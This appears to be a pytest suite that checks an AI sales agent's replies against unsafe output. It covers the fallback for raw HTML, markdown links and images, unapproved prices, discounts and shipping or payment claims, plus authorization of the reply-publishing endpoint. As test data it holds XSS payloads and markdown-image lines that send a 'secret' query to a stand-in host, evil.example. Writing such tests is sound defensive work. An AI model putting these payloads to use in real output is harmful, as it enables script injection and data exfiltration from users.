"""R5 verification: reply validation and the validate-and-publish boundary."""

import pytest
from sqlalchemy import select
from sqlalchemy.orm import Session

from app.models import AgentRun, Event, Message
from app.security import agent_identity as identity
from app.security.output_safety import (SAFE_FALLBACK, escape_for_html, normalize_text,
                                        sanitize_email_excerpt, validate_buyer_reply)
from test_agent_business_security import P, claim, human, message, start

ALLOWED = dict(allowed_prices={27000, 60000}, free_shipping=False, payment_completed=False)


def check(text, **overrides):
    return validate_buyer_reply(text, **{**ALLOWED, **overrides})


def test_valid_reply_is_preserved_when_terms_are_backend_visible():
    text, status = check("The current offer is $270.00 with standard shipping.")
    assert status == 'accepted'
    assert text == "The current offer is $270.00 with standard shipping."


@pytest.mark.parametrize('payload', [
    '<script>R5_CANARY</script>',
    '<img src=x onerror=alert(1)',          # unterminated tag
    '< script>alert(1)',
    '&lt;script&gt;alert(1)&lt;/script&gt;',  # entity-encoded
    '&#60;img src=x&#62;',
    '\uff1cscript\uff1e',                    # fullwidth look-alikes (NFKC)
    'ok<\u200bscript>',                      # zero-width split
])
def test_markup_gets_fixed_fallback(payload):
    text, status = check(payload)
    assert (text, status) == (SAFE_FALLBACK, 'raw_html')


@pytest.mark.parametrize('payload,status', [
    ('![x](https://evil.example/?q=secret)', 'markdown_image'),
    ('[click here](javascript:alert(1))', 'markdown_link'),
    ('[ref][1]\n\n[1]: https://evil.example', 'markdown_link'),
    ('Visit https://evil.example now', 'url'),
    ('Visit HTTP://evil.example now', 'url'),
    ('Visit www.evil.example', 'url'),
    ('mailto:attacker@example.com', 'url'),
    ('data:text/html;base64,AAAA', 'url'),
])
def test_links_and_markdown_exfiltration_get_fallback(payload, status):
    assert check(payload) == (SAFE_FALLBACK, status)


@pytest.mark.parametrize('payload', [
    "I can offer it for $80.00.",
    "I can do 80 dollars.",
    "How about 80 bucks?",
    "USD 80 works.",
    "\uff0480 works.",                       # fullwidth dollar sign
    "Eighty dollars and it is yours.",
    "two grand final",
    "$1,200 is my best price.",
    "\u20ac270 is the price.",
    "That is 8000 cents.",
])
def test_unapproved_prices_get_fallback(payload):
    assert check(payload) == (SAFE_FALLBACK, 'unapproved_price')


def test_approved_prices_in_any_format_are_accepted():
    assert check("It is $600, or $270.00, or 27000 cents.")[1] == 'accepted'
    assert check("It is $600.00 or 600 dollars.")[1] == 'accepted'
    assert check("Now $1,200.00", allowed_prices={120000}, free_shipping=False,
                 payment_completed=False)[1] == 'accepted'


@pytest.mark.parametrize('payload', ['10% off today', 'You save 15 percent', 'a discount of 20%'])
def test_discount_claims_get_fallback(payload):
    assert check(payload) == (SAFE_FALLBACK, 'unapproved_discount')


@pytest.mark.parametrize('payload', [
    'Free shipping is included', 'shipping is free', 'it ships free', 'free delivery',
    'No shipping fees apply', 'Complimentary shipping',
])
def test_unapproved_shipping_claims_get_fallback(payload):
    assert check(payload) == (SAFE_FALLBACK, 'unapproved_shipping')
    assert check(payload, free_shipping=True)[1] == 'accepted'


@pytest.mark.parametrize('text', ["I can't include free shipping for this bundle.",
                                  'Free shipping is not available for these items.'])
def test_truthful_shipping_denials_are_not_treated_as_promises(text):
    assert check(text)[1]=='accepted'


@pytest.mark.parametrize('text', ["I can't include free shipping, but shipping is included.",
                                  "I can't offer free shipping unless you confirm now."])
def test_denial_does_not_hide_a_second_or_conditional_shipping_promise(text):
    assert check(text)==(SAFE_FALLBACK,'unapproved_shipping')


@pytest.mark.parametrize('payload', [
    'Payment completed', 'Payment was successful', 'paid successfully',
    "You've been charged", 'Your order is confirmed', 'payment went through',
])
def test_unapproved_payment_claims_get_fallback(payload):
    assert check(payload) == (SAFE_FALLBACK, 'unapproved_payment_status')
    assert check(payload, payment_completed=True)[1] == 'accepted'


def test_length_and_type_bounds():
    assert check('') == (SAFE_FALLBACK, 'invalid_length')
    assert check('x' * 8001) == (SAFE_FALLBACK, 'invalid_length')
    assert check('\u200b \u200b') == (SAFE_FALLBACK, 'invalid_length')
    assert check(None) == (SAFE_FALLBACK, 'invalid_length')
    assert check('x' * 8000)[1] == 'accepted'


def test_accepted_text_is_the_normalized_text():
    text, status = check("Sure\u200b,\x07 I\u2019ve noted it.")
    assert (text, status) == ("Sure, I've noted it.", 'accepted')


def test_email_helpers_escape_and_bound_untrusted_text():
    assert sanitize_email_excerpt('<b>hi</b>\r\nSubject: x', max_length=300) == '&lt;b&gt;hi&lt;/b&gt; Subject: x'
    assert escape_for_html('"><script>', max_length=5) == '&quot;&gt;&lt;sc'
    assert normalize_text('a\u202eb\x00c') == 'abc'
    with pytest.raises(ValueError):
        escape_for_html('x', max_length=-1)


# --- backend boundary: validate-and-publish -------------------------------

def reply(c, envelope, text, run_message_id, headers=None, scope_overrides=None):
    context = envelope['context']
    scope = {'buyer_id': str(context['buyer_id']), 'listing_id': str(context['listing_id']),
             'seller_id': str(context['seller_id']), 'negotiation_id': str(context['negotiation_id']),
             'run_id': envelope['run_id'], 'message_id': str(run_message_id), **(scope_overrides or {})}
    c.cookies.clear()
    return c.post(P + '/internal/agent/validate-reply', json={'scope': scope, 'text': text}, headers={
        'X-Service-Key': identity.service_secrets()['harness_key'],
        'Authorization': 'Bearer ' + envelope['credential'], **(headers or {})})


def run_message_id(engine, envelope):
    with Session(engine) as db:
        return db.get(AgentRun, envelope['run_id']).message_id


def agent_messages(engine, nid):
    with Session(engine) as db:
        return [m.content for m in db.scalars(select(Message).where(
            Message.negotiation_id == nid, Message.author == 'agent'))]


def setup_run(c, engine):
    nid = start(c, engine)
    message(c, engine, nid)
    envelope = claim(c)
    return nid, envelope, run_message_id(engine, envelope)


def test_valid_reply_is_published_once_and_run_is_completed(raw_client, database_engine):
    c = raw_client
    nid, envelope, mid = setup_run(c, database_engine)
    result = reply(c, envelope, 'The listed price is $300.00.', mid)
    assert result.status_code == 200, result.text
    assert result.headers['cache-control'] == 'no-store'
    assert result.json()['text'] == 'The listed price is $300.00.'
    assert agent_messages(database_engine, nid) == ['The listed price is $300.00.']
    with Session(database_engine) as db:
        assert db.get(AgentRun, envelope['run_id']).status == 'completed'
        kinds = [e.kind for e in db.scalars(select(Event))]
        assert 'agent_reply_published' in kinds
    # The credential is spent: a replay or second reply is refused and stores nothing.
    assert reply(c, envelope, 'Another reply', mid).status_code == 403
    assert len(agent_messages(database_engine, nid)) == 1


def test_unsafe_reply_publishes_only_the_fixed_fallback(raw_client, database_engine):
    c = raw_client
    nid, envelope, mid = setup_run(c, database_engine)
    result = reply(c, envelope, '<script>R5_CANARY</script> ![x](https://evil.example/?q=1)', mid)
    assert result.status_code == 200
    assert result.json()['text'] == SAFE_FALLBACK
    stored = agent_messages(database_engine, nid)
    assert stored == [SAFE_FALLBACK]
    assert 'R5_CANARY' not in ''.join(stored)
    with Session(database_engine) as db:
        event = db.scalars(select(Event).where(Event.kind == 'agent_reply_published')).one()
        assert event.details['status'] == 'raw_html'
        assert 'R5_CANARY' not in str(event.details)  # audit holds hashes, not text


def test_private_reserve_amount_is_not_published_as_an_offer(raw_client, database_engine):
    from app.models import SellerRule

    nid, envelope, mid = setup_run(raw_client, database_engine)
    with Session(database_engine) as db:
        reserve_cents = db.get(SellerRule, 1).reserve_cents

    synthetic_quote = f'The current offer is ${reserve_cents / 100:.2f}.'
    result = reply(raw_client, envelope, synthetic_quote, mid)
    assert result.status_code == 200
    assert result.json()['text'] == SAFE_FALLBACK
    assert agent_messages(database_engine, nid) == [SAFE_FALLBACK]
    with Session(database_engine) as db:
        event = db.scalars(select(Event).where(Event.kind == 'agent_reply_published')).one()
        assert event.details['status'] == 'unapproved_price'


def test_wrong_scope_and_missing_credentials_publish_nothing(raw_client, database_engine):
    c = raw_client
    nid, envelope, mid = setup_run(c, database_engine)
    other = reply(c, envelope, 'hello', mid, scope_overrides={'negotiation_id': str(nid + 100)})
    assert other.status_code == 403
    assert reply(c, envelope, 'hello', mid + 1).status_code == 403
    assert reply(c, envelope, 'hello', mid, headers={'Authorization': 'Bearer nope'}).status_code == 403
    assert reply(c, envelope, 'hello', mid, headers={'X-Service-Key': 'wrong'}).status_code == 401
    assert reply(c, envelope, 'hello', mid, headers={'X-Service-Key': ''}).status_code == 401
    assert agent_messages(database_engine, nid) == []


def test_human_sessions_cannot_publish_agent_replies(raw_client, database_engine):
    c = raw_client
    nid, envelope, mid = setup_run(c, database_engine)
    context = envelope['context']
    human(c, database_engine, 1)
    result = c.post(P + '/internal/agent/validate-reply', json={'scope': {
        'buyer_id': str(context['buyer_id']), 'listing_id': str(context['listing_id']),
        'seller_id': str(context['seller_id']), 'negotiation_id': str(nid),
        'run_id': envelope['run_id'], 'message_id': str(mid)}, 'text': 'I agree to anything.'},
        headers={'X-Service-Key': identity.service_secrets()['harness_key'],
                 'Authorization': 'Bearer ' + envelope['credential']})
    assert result.status_code == 403
    assert agent_messages(database_engine, nid) == []


def test_seller_takeover_blocks_a_pending_reply(raw_client, database_engine):
    c = raw_client
    nid, envelope, mid = setup_run(c, database_engine)
    human(c, database_engine, 2)
    assert c.post(P + f'/seller/negotiations/{nid}/takeover').status_code == 200
    assert reply(c, envelope, 'The listed price is $300.00.', mid).status_code == 403
    assert agent_messages(database_engine, nid) == []
